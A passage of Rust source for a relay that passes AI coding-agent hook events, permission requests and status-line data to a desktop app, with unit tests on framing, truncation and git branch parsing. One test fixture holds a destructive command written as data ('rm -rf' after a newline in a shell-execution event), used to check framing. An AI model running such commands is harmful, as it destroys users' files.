    let added = lines.iter().filter(|l| l.starts_with('+')).count();
    let removed = lines.iter().filter(|l| l.starts_with('-')).count();
    let mut diff = lines.join("\n");
    let cut = diff.len() > room;
    if cut {
        let mut end = room;
        while end > 0 && !diff.is_char_boundary(end) {
            end -= 1;
        }
        diff.truncate(end);
    }
    serde_json::json!({
        "file": file,
        "added": added,
        "removed": removed,
        "created": created,
        "diff": diff,
        "cut": cut,
    })
}

/// `nobi-hook statusline`: Claude Code's status line command. It hands us the
/// session's context use, cost and plan limits on stdin; we pass them to the
/// island (never waiting for it) and print a short line for Claude Code to show.
/// Beside a line of the user's own nobody sees that one (`reads_along`, src-tauri/src/hooks.rs).
fn status_line() {
    let raw = read_input().unwrap_or_default();
    let raw = raw.strip_prefix(&[0xEF, 0xBB, 0xBF]).unwrap_or(&raw);
    let data: serde_json::Value = serde_json::from_slice(raw).unwrap_or(serde_json::Value::Null);
    if let Some(line) = status_payload(&data, &Context::from_env(None).entrypoint) {
        let (tx, rx) = mpsc::channel::<()>();
        std::thread::spawn(move || {
            let _ = talk(&line, false);
            let _ = tx.send(());
        });
        // The status line redraws while we run: never hold it up for long.
        let _ = rx.recv_timeout(Duration::from_millis(400));
    }
    let mut out = std::io::stdout();
    let _ = writeln!(out, "{}", status_text(&data, app_words()));
    let _ = out.flush();
}

/// The few fields of the status line input the island uses, as a hook event.
/// `entrypoint`: the session's CLAUDE_CODE_ENTRYPOINT (`Context`).
fn status_payload(data: &serde_json::Value, entrypoint: &str) -> Option<String> {
    let session = data.get("session_id")?.as_str()?;
    let number = |path: &[&str]| -> serde_json::Value {
        let mut v = data;
        for key in path {
            match v.get(*key) {
                Some(next) => v = next,
                None => return serde_json::Value::Null,
            }
        }
        if v.is_number() {
            v.clone()
        } else {
            serde_json::Value::Null
        }
    };
    let cwd = data
        .get("workspace")
        .and_then(|w| w.get("current_dir"))
        .or_else(|| data.get("cwd"))
        .and_then(|v| v.as_str())
        .unwrap_or("");
    let model = data.get("model").and_then(|m| m.get("display_name")).and_then(|v| v.as_str()).unwrap_or("");
    let window = |name: &str| {
        serde_json::json!({
            "used": number(&["rate_limits", name, "used_percentage"]),
            "resets_at": number(&["rate_limits", name, "resets_at"]),
        })
    };
    let mut payload = serde_json::json!({
        "hook_event_name": "StatusLine",
        "session_id": session,
        "cwd": cwd,
        "model": model.chars().take(80).collect::<String>(),
        "context_used": number(&["context_window", "used_percentage"]),
        "cost_usd": number(&["cost", "total_cost_usd"]),
        "five_hour": window("five_hour"),
        "seven_day": window("seven_day"),
        "entrypoint": entrypoint,
    });
    // A handful of short strings: capped, the line is always a fraction of a frame.
    truncate_strings(&mut payload, MAX_FIELD_LEN);
    let mut line = to_json(&payload);
    line.push('\n');
    Some(line)
}

/// What the status line says, by the app's language (`LANGS` in
/// src-tauri/src/i18n.rs): the context window, the five-hour and the seven-day
/// limit, and how a percentage is written.
type Words = [&'static str; 4];
const WORDS: [(&str, Words); 17] = [
    ("en", ["ctx", "5h", "7d", "{n}%"]),
    ("tr", ["bağlam", "5 sa", "7 gün", "%{n}"]),
    ("de", ["Kontext", "5 Std.", "7 Tage", "{n} %"]),
    ("es", ["contexto", "5 h", "7 días", "{n} %"]),
    ("fr", ["contexte", "5 h", "7 j", "{n} %"]),
    ("id", ["konteks", "5 jam", "7 hari", "{n}%"]),
    ("it", ["contesto", "5 h", "7 g", "{n}%"]),
    ("ja", ["コンテキスト", "5時間", "7日", "{n}%"]),
    ("ko", ["컨텍스트", "5시간", "7일", "{n}%"]),
    ("nl", ["context", "5 u", "7 d", "{n}%"]),
    ("pl", ["kontekst", "5 godz.", "7 dni", "{n}%"]),
    ("pt-BR", ["contexto", "5 h", "7 dias", "{n}%"]),
    ("ru", ["контекст", "5 ч", "7 дн.", "{n} %"]),
    ("uk", ["контекст", "5 год", "7 дн.", "{n} %"]),
    ("vi", ["ngữ cảnh", "5 giờ", "7 ngày", "{n}%"]),
    ("zh-Hans", ["上下文", "5 小时", "7 天", "{n}%"]),
    ("zh-Hant", ["上下文", "5 小時", "7 天", "{n}%"]),
];

/// The app's language, from the file it leaves next to this program
/// (`RELAY_LANG` in src-tauri/src/hooks.rs). Read from the relay's own folder,
/// never through $HOME, a variable or an argument a project's settings could
/// set; a few bytes at most, and anything amiss is English. It may have been
/// started through a link (`nobi`), which stands somewhere else.
fn app_lang() -> Option<Vec<u8>> {
    let exe = std::env::current_exe().ok()?.canonicalize().ok()?;
    let mut bytes = Vec::new();
    std::fs::File::open(exe.parent()?.join("lang")).ok()?.take(8).read_to_end(&mut bytes).ok()?;
    Some(bytes)
}

fn app_words() -> &'static Words {
    words_in(app_lang().as_deref())
}

/// The words of exactly the language named; of anything else, or nothing, English.
fn words_in(lang: Option<&[u8]>) -> &'static Words {
    let (_, words) = WORDS.iter().find(|(code, _)| lang == Some(code.as_bytes())).unwrap_or(&WORDS[0]);
    words
}

/// What Claude Code shows: the model, context use and plan limits, whatever of
/// them it sent — "ctx 23%" in English, "bağlam %23" in Turkish, which puts
/// the sign first, as the island does.
fn status_text(data: &serde_json::Value, [ctx, five, seven, percent]: &Words) -> String {
    let pct = |path: &[&str], label: &str| -> Option<String> {
        let mut v = data;
        for key in path {
            v = v.get(*key)?;
        }
        let n = v.as_f64()?.round() as i64;
        Some(format!("{label} {}", percent.replace("{n}", &n.to_string())))
    };
    let model = data.get("model").and_then(|m| m.get("display_name")).and_then(|v| v.as_str());
    let parts: Vec<String> = [
        model.map(|m| m.chars().filter(|c| !c.is_control()).take(40).collect()),
        pct(&["context_window", "used_percentage"], ctx),
        pct(&["rate_limits", "five_hour", "used_percentage"], five),
        pct(&["rate_limits", "seven_day", "used_percentage"], seven),
    ]
    .into_iter()
    .flatten()
    .collect();
    if parts.is_empty() {
        "Nobi".to_string()
    } else {
        format!("Nobi · {}", parts.join(" · "))
    }
}

/// Caps every string in the payload. Returns true when anything was cut.
fn truncate_strings(value: &mut serde_json::Value, limit: usize) -> bool {
    match value {
        serde_json::Value::String(s) => {
            if s.len() <= limit {
                return false;
            }
            // Cut on a char boundary; a lone byte index can split UTF-8.
            let mut end = limit;
            while end > 0 && !s.is_char_boundary(end) {
                end -= 1;
            }
            s.truncate(end);
            s.push('…');
            true
        }
        serde_json::Value::Array(items) => {
            items.iter_mut().fold(false, |cut, item| truncate_strings(item, limit) | cut)
        }
        serde_json::Value::Object(map) => map.values_mut().fold(false, |cut, item| truncate_strings(item, limit) | cut),
        _ => false,
    }
}

/// Connect, send, and — for a permission request — wait for the island's word.
fn talk(payload: &str, waits_for_answer: bool) -> Option<String> {
    talk_on(os::connect()?, payload, waits_for_answer)
}

/// `talk` over a connection already open, whatever it runs on: sends the line
/// and, when asked to, reads the app's one-line answer.
fn talk_on(mut pipe: impl Read + Write, payload: &str, waits_for_answer: bool) -> Option<String> {
    if !waits_for_answer {
        if pipe.write_all(payload.as_bytes()).is_ok() {
            let _ = pipe.flush();
        }
        return None;
    }
    let mut answer = None;
    converse(pipe, payload, |line| {
        answer = Some(line);
        false
    });
    answer
}

/// Sends the line and hands each line the app sends back to `say`, until it has
/// heard enough (false) or the app hangs up.
fn converse(mut pipe: impl Read + Write, payload: &str, mut say: impl FnMut(String) -> bool) {
    if pipe.write_all(payload.as_bytes()).is_err() {
        return;
    }
    let _ = pipe.flush();

    // Only read from here on, and never shut the sending half: the app watches
    // the connection while the card waits, and end-of-file there means we are
    // gone — the agent stopped waiting — so the card leaves the island.
    // An answer to a question or a plan echoes the tool's input and can be long,
    // so each chunk is searched once, not the whole buffer.
    let mut buf = Vec::new();
    let mut chunk = [0u8; 8192];
    let line = |buf: &mut Vec<u8>| {
        let text = String::from_utf8_lossy(buf).trim().to_string();
        buf.clear();
        (!text.is_empty()).then_some(text)
    };
    loop {
        let n = match pipe.read(&mut chunk) {
            Ok(0) | Err(_) => break,
            Ok(n) => n,
        };
        let mut rest = &chunk[..n];
        while let Some(end) = rest.iter().position(|&b| b == b'\n') {
            buf.extend_from_slice(&rest[..end]);
            rest = &rest[end + 1..];
            if line(&mut buf).is_some_and(|text| !say(text)) {
                return;
            }
        }
        buf.extend_from_slice(rest);
    }
    // An answer the app sent without its newline before it hung up.
    if let Some(text) = line(&mut buf) {
        say(text);
    }
}

/// The app's rules for a line from the relay (`read_frame` in
/// src-tauri/src/pipe.rs): the bytes before the first newline, at most
/// `MAX_FRAME` of them. A stream that ends before a newline is dropped unread,
/// and a longer line is refused.
#[cfg(test)]
fn app_frame(mut wire: impl Read) -> Result<Vec<u8>, &'static str> {
    let mut frame = Vec::new();
    let mut chunk = [0u8; 4096];
    loop {
        let n = wire.read(&mut chunk).map_err(|_| "read failed: dropped")?;
        if n == 0 {
            return Err("ended before a newline: dropped");
        }
        let newline = chunk[..n].iter().position(|&b| b == b'\n');
        let end = newline.unwrap_or(n);
        if frame.len() + end > MAX_FRAME {
            return Err("longer than the limit: refused");
        }
        frame.extend_from_slice(&chunk[..end]);
        if newline.is_some() {
            return Ok(frame);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn parsed(s: &str) -> serde_json::Value {
        serde_json::from_str(&decision_json(s).expect("a decision")).unwrap()
    }

    /// Runs a hook payload through `prepare` and the app's frame rules, and
    /// returns what the app would read.
    fn through_the_app(raw: &serde_json::Value, provider: &str) -> (serde_json::Value, String) {
        let Ready { line, event, .. } =
            prepare(raw.to_string().as_bytes(), provider, String::new(), None, &Context::default()).unwrap();
        let frame = app_frame(line.as_bytes()).expect("the app takes the frame");
        assert_eq!(frame.len() + 1, line.len(), "one frame, ended by its newline");
        (serde_json::from_slice(&frame).unwrap(), event)
    }

    /// `parts` as they come in, each after its pause, and then nothing more — or, with
    /// `ends`, the end of the pipe.
    fn gathered(parts: &[(&str, u64)], ends: bool) -> (String, Duration) {
        let (tx, rx) = mpsc::channel();
        let parts: Vec<(String, u64)> = parts.iter().map(|(text, ms)| (text.to_string(), *ms)).collect();
        let (hold, held) = mpsc::channel::<()>();
        std::thread::spawn(move || {
            for (text, ms) in parts {
                std::thread::sleep(Duration::from_millis(ms));
                let _ = tx.send(Some(text.into_bytes()));
            }
            if !ends {
                let _ = held.recv();
            }
        });
        let began = std::time::Instant::now();
        let raw = gather(&rx, Duration::from_millis(600)).expect("read");
        drop(hold);
        (String::from_utf8(raw).unwrap(), began.elapsed())
    }

    #[test]
    fn an_agent_that_leaves_the_pipe_open_does_not_hold_the_relay() {
        let whole = r#"{"hook_event_name":"Stop","session_id":"s"}"#;
        let (text, took) = gathered(&[(whole, 0)], false);
        assert_eq!(text, whole);
        assert!(took < Duration::from_millis(500), "it is whole: {took:?}");
        let (text, _) = gathered(&[(&whole[..9], 0), (&whole[9..], 250)], false);
        assert_eq!(text, whole, "in two parts, with a pause between them");
        let (text, took) = gathered(&[(&whole[..9], 0)], false);
        assert_eq!(text, &whole[..9], "the rest never comes");
        assert!(took >= Duration::from_millis(600) && took < Duration::from_secs(5), "{took:?}");
        assert_eq!(gathered(&[("", 0)], true).0, "");
    }

    #[test]
    fn the_nearest_claude_s_own_word_is_found() {
        let home = std::env::temp_dir().join(format!("nobi-pulse-file-{}", std::process::id()));
        let sessions = home.join("sessions");
        std::fs::create_dir_all(&sessions).unwrap();
        std::fs::write(sessions.join("812.json"), "{}").unwrap();
        std::fs::write(sessions.join("40.json"), "{}").unwrap();
        let chain = [(990, "sh".to_string()), (812, "claude".into()), (40, "claude".into())];
        let transcript = home.join("projects").join("-w-app").join("s.jsonl");
        let found = Some(sessions.join("812.json"));
        assert_eq!(pulse_file(None, &transcript.to_string_lossy(), &chain), found, "from where the transcript is");
        assert_eq!(pulse_file(Some(&home), "", &chain), found, "from the folder it was given");
        assert_eq!(pulse_file(None, "", &chain), None);
        assert_eq!(pulse_file(None, &home.join("else").join("-w-app").join("s.jsonl").to_string_lossy(), &chain), None);
        assert_eq!(pulse_file(Some(&home), "", &chain[..1]), None);
        let context = Context { config: Some(home.clone()), ..Context::default() };
        let raw =
            br#"{"hook_event_name":"SessionStart","session_id":"s","cwd":"/w","nobi_pulse":"/etc/sessions/1.json"}"#;
        let sent = |provider: &str| {
            let ready = prepare(raw, provider, String::new(), Some(chain.to_vec()), &context).unwrap();
            serde_json::from_str::<serde_json::Value>(&ready.line).unwrap()["nobi_pulse"].clone()
        };
        assert_eq!(sent("claude"), serde_json::json!(sessions.join("812.json")));
        assert_eq!(sent("codex"), serde_json::Value::Null);
        std::fs::remove_dir_all(&home).unwrap();
    }

    #[test]
    fn decision_json_matches_the_documented_shape() {
        // Compared as values: key order depends on serde_json features unified
        // across the workspace, and JSON does not care.
        assert_eq!(
            parsed("allow"),
            serde_json::json!({
                "hookSpecificOutput": { "hookEventName": "PermissionRequest", "decision": { "behavior": "allow" } }
            })
        );
        let deny = parsed("deny");
        let d = &deny["hookSpecificOutput"]["decision"];
        assert_eq!(d["behavior"], "deny");
        assert_eq!(d["interrupt"], false, "a plain deny lets Claude carry on");
        assert!(d["message"].as_str().unwrap().contains("Nobi"));
        assert!(deny.get("continue").is_none());
    }

    #[test]
    fn a_reason_reaches_claude_escaped() {
        let out = parsed(r#"{"behavior":"deny","message":"Bunu yapma \"lütfen\"\u0007 — önce sor"}"#);
        let d = &out["hookSpecificOutput"]["decision"];
        assert_eq!(d["message"], "Bunu yapma \"lütfen\" — önce sor");
        assert_eq!(d["interrupt"], false, "no flag: a plain deny");
        let plain = parsed(r#"{"behavior":"deny","message":"Use the script","interrupt":false,"stop":false}"#);
        assert_eq!(plain["hookSpecificOutput"]["decision"]["interrupt"], false);
        assert!(plain.get("continue").is_none());
    }

    #[test]
    fn every_call_of_claude_code_is_checked_whole() {
        let long = "x".repeat(MAX_FIELD_LEN * 3);
        let call = |tool: &str, input: serde_json::Value| {
            serde_json::json!({
                "hook_event_name": "PreToolUse", "session_id": "s", "cwd": "/w", "permission_mode": "auto",
                "tool_name": tool, "tool_input": input, "tool_use_id": "t1", "nobi_check": "forged"
            })
        };
        // The dangerous half of a command may be past the cut of an event that
        // is only shown: the app gets as much of it as of a permission request.
        let (sent, event) = through_the_app(&call("Bash", serde_json::json!({ "command": long })), "claude");
        assert_eq!((event.as_str(), &sent[CHECK_FLAG]), ("PreToolUse", &serde_json::Value::Bool(true)));
        assert_eq!(sent["tool_input"]["command"].as_str().unwrap().len(), long.len());
        assert!(sent.get(TRUNCATED_FLAG).is_none());
        // An event that is only told what the user wrote comes as short as ever.
        let mut done = call("Bash", serde_json::json!({ "command": long }));
        done["hook_event_name"] = "PostToolUse".into();
        let (sent, _) = through_the_app(&done, "claude");
        assert_eq!(sent[CHECK_FLAG], true);
        assert!(sent["tool_input"]["command"].as_str().unwrap().len() < long.len());
        // Codex's and Qwen Code's calls come the same way. Cursor asks about every
        // command as it is, and the others take no word: Amp's plugin from before 4.9.1 among them.
        for provider in ["codex", "qwen"] {
            let (sent, _) = through_the_app(&call("Bash", serde_json::json!({ "command": long })), provider);
            assert_eq!(sent[CHECK_FLAG], true, "{provider}");
            assert_eq!(sent["tool_input"]["command"].as_str().unwrap().len(), long.len(), "{provider}");
        }
        for provider in ["cursor", "amp", "agent:aider"] {
            let (sent, _) = through_the_app(&call("Bash", serde_json::json!({ "command": "ls" })), provider);
            assert!(sent.get(CHECK_FLAG).is_none(), "{provider}");
        }
    }

    #[test]
    fn the_app_may_say_more_than_one_thing() {
        let mut app = answers(&[b"{\"behavior\":\"wait\"}\n{\"beh", b"avior\":\"ask\"}\n", b"last"]);
        let mut heard = Vec::new();
        converse(&mut app, "event\n", |line| {
            heard.push(line);
            true
        });
        assert_eq!(heard, [r#"{"behavior":"wait"}"#, r#"{"behavior":"ask"}"#, "last"]);
    }

    #[test]
    fn the_last_answer_of_a_turn_comes_whole_and_once() {
        let long = "Bitti. ".repeat(700);
        let stop = |field: &str, text: &str| serde_json::json!({ "hook_event_name": "Stop", "cwd": "/w", field: text });
        for (provider, field) in [
            ("claude", "last_assistant_message"),
            ("codex", "last_assistant_message"),
            ("qwen", "last_assistant_message"),
        ] {
            let (sent, _) = through_the_app(&stop(field, &long), provider);
            assert_eq!(sent["nobi_answer"], serde_json::json!({ "text": long.trim(), "cut": false }), "{provider}");
            assert!(sent.get(field).is_none(), "not a second time");
            assert!(sent.get(TRUNCATED_FLAG).is_none());
        }
        let gemini = serde_json::json!({ "hook_event_name": "AfterAgent", "cwd": "/w", "prompt_response": "Done" });
        assert_eq!(through_the_app(&gemini, "gemini").0["nobi_answer"]["text"], "Done");
        let cursor = serde_json::json!({ "hook_event_name": "afterAgentResponse", "text": "Done" });
        assert_eq!(through_the_app(&cursor, "cursor").0["nobi_answer"]["text"], "Done");
        // Longer than anybody reads on an island: cut, and said so.
        let (sent, _) = through_the_app(&stop("last_assistant_message", &"ş".repeat(MAX_ANSWER)), "claude");
        assert_eq!(sent["nobi_answer"]["cut"], true);
        assert!(sent["nobi_answer"]["text"].as_str().unwrap().len() <= MAX_ANSWER);
        // Nothing said, nothing sent; and only the end of a turn has it.
        assert!(through_the_app(&stop("last_assistant_message", "  "), "claude").0.get("nobi_answer").is_none());
        let sub = serde_json::json!({ "hook_event_name": "SubagentStop", "cwd": "/w", "last_assistant_message": "x" });
        assert!(through_the_app(&sub, "claude").0.get("nobi_answer").is_none());
    }

    /// A folder for one test, gone with it.
    struct Folder(std::path::PathBuf);

    impl Folder {
        fn new(tag: &str) -> Self {
            let dir = std::env::temp_dir().join(format!("nobi-relay-{tag}-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&dir);
            std::fs::create_dir_all(&dir).unwrap();
            Self(dir)
        }

        fn write(&self, path: &str, text: &str) {
            let file = self.0.join(path);
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            std::fs::write(file, text).unwrap();
        }
    }

    impl Drop for Folder {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    #[test]
    fn the_branch_is_read_without_git() {
        let branch_of = |cwd: &Path| checkout_of(cwd).and_then(|checkout| checkout.branch);
        let f = Folder::new("branch");
        f.write("repo/.git/HEAD", "ref: refs/heads/fix/parser\n");
        f.write("repo/packages/app/a.txt", "");
        assert_eq!(branch_of(&f.0.join("repo")).as_deref(), Some("fix/parser"));
        assert_eq!(branch_of(&f.0.join("repo/packages/app")).as_deref(), Some("fix/parser"), "from below");
        // A worktree: a file that names the real folder, from its own place or in full.
        f.write("repo/.git/worktrees/second/HEAD", "ref: refs/heads/second\n");
        f.write("second/.git", "gitdir: ../repo/.git/worktrees/second\n");
        assert_eq!(branch_of(&f.0.join("second")).as_deref(), Some("second"));
        // On no branch: the commit.
        f.write("repo/.git/HEAD", "346f474a1b2c3d4e5f60718293a4b5c6d7e8f901\n");
        assert_eq!(branch_of(&f.0.join("repo")).as_deref(), Some("346f474"));
        // A name made to look like something else shows as what it is.
        f.write("repo/.git/HEAD", "ref: refs/heads/a\u{202e}b\u{200b}c\n");
        assert_eq!(branch_of(&f.0.join("repo")).as_deref(), Some("abc"));
        for odd in ["", "garbage", "ref: refs/heads/.invalid", "ref:"] {
            f.write("repo/.git/HEAD", odd);
            assert_eq!(branch_of(&f.0.join("repo")), None, "{odd:?}");
        }
        assert_eq!(branch_of(Path::new("relative")), None);
        f.write("odd/.git", "not a pointer");
        assert_eq!(branch_of(&f.0.join("odd")), None);
    }

    #[test]
    fn a_work_tree_says_whose_it_is() {
        let f = Folder::new("trees");
        let tree = |at: &str, git: &str| {
            f.write(&format!("{git}/HEAD"), "ref: refs/heads/fix\n");
            f.write(&format!("{at}/.git"), &format!("gitdir: {}\n", f.0.join(git).display()));
            f.write(&format!("{at}/src/a.txt"), "");
            checkout_of(&f.0.join(at).join("src")).unwrap().tree.map(|(of, name)| format!("{of}: {name}"))
        };
        assert_eq!(tree("shop/.nobi/worktrees/fix", "shop/.git/worktrees/fix").as_deref(), Some("shop: fix"));
        assert_eq!(tree("shop-next", "shop/.git/worktrees/shop-next").as_deref(), Some("shop: shop-next"));
        assert_eq!(tree("away/ab12/shop", "shop/.git/worktrees/shop1").as_deref(), Some("shop: ab12"));
        assert_eq!(tree("next", "shop.git/worktrees/next").as_deref(), Some("shop: next"));
        assert_eq!(tree("web/next", "web/.bare/worktrees/next").as_deref(), Some("web: next"));
        assert_eq!(tree("shop/lib", "shop/.git/modules/lib"), None, "a submodule");
        f.write("shop/.git/HEAD", "ref: refs/heads/main\n");
        assert_eq!(checkout_of(&f.0.join("shop")).unwrap().tree, None, "the project itself");
    }

    #[test]
    fn a_session_says_its_branch_and_its_tab_where_they_matter() {
        let context = Context {
            git: Some(|cwd| Checkout { branch: Some(format!("on {cwd}")), tree: Some(("shop".into(), "fix".into())) }),
            place: vec![("TMUX_PANE", "%3".into())],
            ..Context::default()
        };
        let sent = |event: &str, parents: Option<Vec<(u32, String)>>| {
            let raw = serde_json::json!({ "hook_event_name": event, "session_id": "s", "cwd": "/w" }).to_string();
            let Ready { line, .. } = prepare(raw.as_bytes(), "claude", String::new(), parents, &context).unwrap();
            serde_json::from_str::<serde_json::Value>(&line).unwrap()
        };
        let prompt = sent("UserPromptSubmit", Some(vec![(7, "zsh".into())]));
        assert_eq!((&prompt["nobi_branch"], &prompt["nobi_place"]["TMUX_PANE"]), (&"on /w".into(), &"%3".into()));
        assert_eq!(prompt["nobi_tree"], serde_json::json!({ "of": "shop", "name": "fix" }));
        // Many a second: neither is looked up, nor sent.
        let tool = sent("PostToolUse", None);
        assert!(["nobi_branch", "nobi_tree", "nobi_place"].iter().all(|name| tool.get(name).is_none()));
    }

    #[test]
    fn deny_and_stop_ends_the_turn() {
        // What the app sends for "Deny and stop".
        let out = parsed(r#"{"behavior":"deny","message":"Dur","interrupt":true,"stop":true}"#);
        assert_eq!(out["hookSpecificOutput"]["decision"]["interrupt"], true);
        assert_eq!(out["continue"], false);
        assert_eq!(out["stopReason"], "Dur");
        // `stop` on an allow is meaningless and ignored.
        assert!(parsed(r#"{"behavior":"allow","stop":false}"#).get("continue").is_none());
    }

    #[test]
    fn cursor_is_told_to_ask_whenever_nobi_gives_no_decision() {
        // Closed, paused, handed back, timed out, or input that could not be read:
        // never a deny that blames an app that may well be running.
        let ask: serde_json::Value =
            serde_json::from_str(&no_decision_json("cursor", "PermissionRequest").unwrap()).unwrap();
        assert_eq!(ask["permission"], "ask");
        let note = ask["user_message"].as_str().unwrap();
        assert!(note.contains("left this request to Cursor") && note.contains("Cursor'a bıraktı"), "{note}");
        assert!(ask.get("agent_message").is_none());
        let prompt: serde_json::Value =
            serde_json::from_str(&no_decision_json("cursor", "UserPromptSubmit").unwrap()).unwrap();
        assert_eq!(prompt, serde_json::json!({ "continue": true }));
        // Display-only events, Claude Code and Codex: silence, and they ask themselves.
        assert!(no_decision_json("cursor", "PostToolUse").is_none());
        assert!(no_decision_json("claude", "PermissionRequest").is_none());
        assert!(no_decision_json("codex", "PermissionRequest").is_none());
        // An answer the relay does not understand is no decision either.
        assert!(cursor_decision_json("PermissionRequest", r#"{"behavior":"ask"}"#).is_none());
        assert!(cursor_decision_json("PermissionRequest", "garbage").is_none());
    }

    #[test]
    fn cursor_events_are_named_like_claude_codes_even_unread() {
        // The command line names the event even when stdin cannot be parsed.
        assert_eq!(event_name("cursor", "beforeShellExecution"), "PermissionRequest");
        assert_eq!(event_name("cursor", "beforeMCPExecution"), "PermissionRequest");
        assert_eq!(event_name("cursor", "beforeSubmitPrompt"), "UserPromptSubmit");
        assert_eq!(event_name("cursor", "afterShellExecution"), "PostToolUse");
        assert_eq!(event_name("cursor", "afterAgentResponse"), "Stop");
        assert_eq!(event_name("cursor", "somethingNew"), "somethingNew");
        assert_eq!(event_name("claude", "beforeShellExecution"), "beforeShellExecution");
        assert_eq!(event_name("codex", "PermissionRequest"), "PermissionRequest");
        // Unparseable input, such as a lone surrogate serde_json refuses.
        let lone = br#"{"hook_event_name":"beforeShellExecution","command":"echo \ud83d"}"#;
        assert!(prepare(lone, "cursor", "beforeShellExecution".into(), None, &Context::default()).is_none());
    }

    #[test]
    fn every_line_the_relay_sends_is_one_frame_the_app_takes() {
        let events = [
            ("claude", serde_json::json!({ "hook_event_name": "SessionStart", "session_id": "s", "cwd": "/w" })),
            (
                "claude",
                serde_json::json!({ "hook_event_name": "UserPromptSubmit", "session_id": "s", "cwd": "/w", "prompt": "çalış\nşimdi" }),
            ),
            (
                "claude",
                serde_json::json!({ "hook_event_name": "PreToolUse", "session_id": "s", "cwd": "/w", "tool_name": "Bash", "tool_input": { "command": "ls" } }),
            ),
            (
                "claude",
                serde_json::json!({ "hook_event_name": "PermissionRequest", "session_id": "s", "cwd": "/w", "tool_name": "Bash", "tool_input": { "command": "a\nb\r\n\"c\"" } }),
            ),
            (
                "claude",
                serde_json::json!({ "hook_event_name": "PostToolUse", "session_id": "s", "cwd": "/w", "tool_name": "Write", "tool_input": { "file_path": "/w/a", "content": "x\ny" } }),
            ),
            (
                "codex",
                serde_json::json!({ "hook_event_name": "PermissionRequest", "session_id": "s", "cwd": "/w", "tool_name": "Bash", "tool_input": { "command": "ls" } }),
            ),
            (
                "cursor",
                serde_json::json!({ "hook_event_name": "beforeShellExecution", "conversation_id": "c", "command": "ls\nrm -rf x", "cwd": "/w" }),
            ),
            (
                "cursor",
                serde_json::json!({ "hook_event_name": "beforeMCPExecution", "conversation_id": "c", "tool_name": "q", "tool_input": "{\"a\":1}" }),
            ),
        ];
        for (provider, raw) in events {
            let (sent, _) = through_the_app(&raw, provider);
            assert!(sent["hook_event_name"].is_string(), "{raw}");
        }
        let status = status_payload(&serde_json::json!({ "session_id": "s", "cwd": "/w" }), "").unwrap();
        assert!(app_frame(status.as_bytes()).is_ok());
        assert!(app_frame(&b"{}"[..]).is_err(), "the rule the bridge once broke");
    }

    #[test]
    fn a_request_too_large_for_one_frame_is_cut_evenly_to_fit() {
        // Nine edits of two 70 KB strings: 1.2 MB after the per-field cap, more
        // than the app reads. Every edit survives, each cut to the same length.
        let edits: Vec<serde_json::Value> = (0..9)
            .map(|i| serde_json::json!({ "old_string": format!("{i}").repeat(70_000), "new_string": "ş".repeat(35_000) }))
            .collect();
        let raw = serde_json::json!({
            "hook_event_name": "PermissionRequest", "session_id": "s1", "cwd": "/home/dev/proj",
            "tool_name": "MultiEdit", "tool_input": { "file_path": "/home/dev/proj/a.rs", "edits": edits },
        });
        let (sent, event) = through_the_app(&raw, "claude");
        assert_eq!(event, "PermissionRequest");
        assert_eq!(sent[TRUNCATED_FLAG], true, "cut, and the app is told so");
        assert_eq!((sent["session_id"].as_str(), sent["cwd"].as_str()), (Some("s1"), Some("/home/dev/proj")));
        assert_eq!(sent["tool_name"], "MultiEdit");
        assert_eq!(sent["tool_input"]["file_path"], "/home/dev/proj/a.rs");
        let sent_edits = sent["tool_input"]["edits"].as_array().unwrap();
        assert_eq!(sent_edits.len(), 9);
        let olds: Vec<usize> = sent_edits.iter().map(|e| e["old_string"].as_str().unwrap().len()).collect();
        assert!(olds.iter().all(|n| *n == olds[0]), "evenly: {olds:?}");
        assert!(olds[0] > 40_000 && olds[0] < 65_000, "as much as fits: {}", olds[0]);
        assert!(sent_edits.iter().all(|e| e["new_string"].as_str().unwrap().ends_with('…')));
    }

    #[test]
    fn escapes_count_toward_the_frame() {
        // Quotes and control characters take two to six bytes on the wire each:
        // 325 000 bytes of text, under every field cap, are 1.1 MB as JSON.
        let n = 65_000;
        let raw = serde_json::json!({
            "hook_event_name": "PermissionRequest", "session_id": "s", "cwd": "/w", "tool_name": "mcp__x__y",
            "tool_input": {
                "a": "\"".repeat(n), "b": "\u{1}".repeat(n), "c": "\\".repeat(n), "d": "\u{2}".repeat(n), "e": "z".repeat(n),
            },
        });
        assert!(raw.to_string().len() > MAX_FRAME);
        let (sent, _) = through_the_app(&raw, "claude");
        assert_eq!(sent[TRUNCATED_FLAG], true);
        assert_eq!(sent["tool_name"], "mcp__x__y");
        assert!(sent["tool_input"]["e"].as_str().unwrap().len() > 50_000, "as much as fits");
    }

    #[test]
    fn display_only_events_fit_one_frame_too() {
        let edits: Vec<serde_json::Value> = (0..600)
            .map(|_| serde_json::json!({ "old_string": "o".repeat(1_500), "new_string": "n".repeat(1_500) }))
            .collect();
        let raw = serde_json::json!({
            "hook_event_name": "PreToolUse", "session_id": "s", "cwd": "/w",
            "tool_name": "MultiEdit", "tool_input": { "file_path": "/w/f", "edits": edits },
        });
        let (sent, event) = through_the_app(&raw, "claude");
        assert_eq!(event, "PreToolUse");
        assert_eq!(sent["tool_input"]["edits"].as_array().unwrap().len(), 600);
        assert_eq!(sent[TRUNCATED_FLAG], true);
    }

    #[test]
    fn a_request_that_fits_is_left_alone() {
        let raw = serde_json::json!({
            "hook_event_name": "PermissionRequest", "session_id": "s", "cwd": "/w", "tool_name": "Write",
            "tool_input": { "file_path": "/w/big.txt", "content": "ç".repeat(30_000) },
        });
        let (sent, _) = through_the_app(&raw, "claude");
        assert!(sent.get(TRUNCATED_FLAG).is_none());
        assert_eq!(sent["tool_input"]["content"].as_str().unwrap().chars().count(), 30_000);
        // Exactly at the limit is still one frame; one byte more is not.
        let mut at_limit = vec![b'x'; MAX_FRAME];
        at_limit.push(b'\n');
        assert_eq!(app_frame(at_limit.as_slice()).unwrap().len(), MAX_FRAME);
        at_limit.insert(0, b'x');
        assert!(app_frame(at_limit.as_slice()).is_err());
    }

    #[test]
    fn a_shape_too_large_to_cut_goes_whole_with_what_it_is_up_front() {
        // No string to cut: the numbers alone are over a megabyte. The app
        // refuses it and records it from the line's start, so that start names
        // the event, the session, the folder and the tool.
        let raw = serde_json::json!({
            "session_id": "s1", "cwd": "/w", "hook_event_name": "PermissionRequest",
            "tool_input": { "rows": vec![12345; 200_000] }, "tool_name": "mcp__db__insert",
        });
        let Ready { line, .. } =
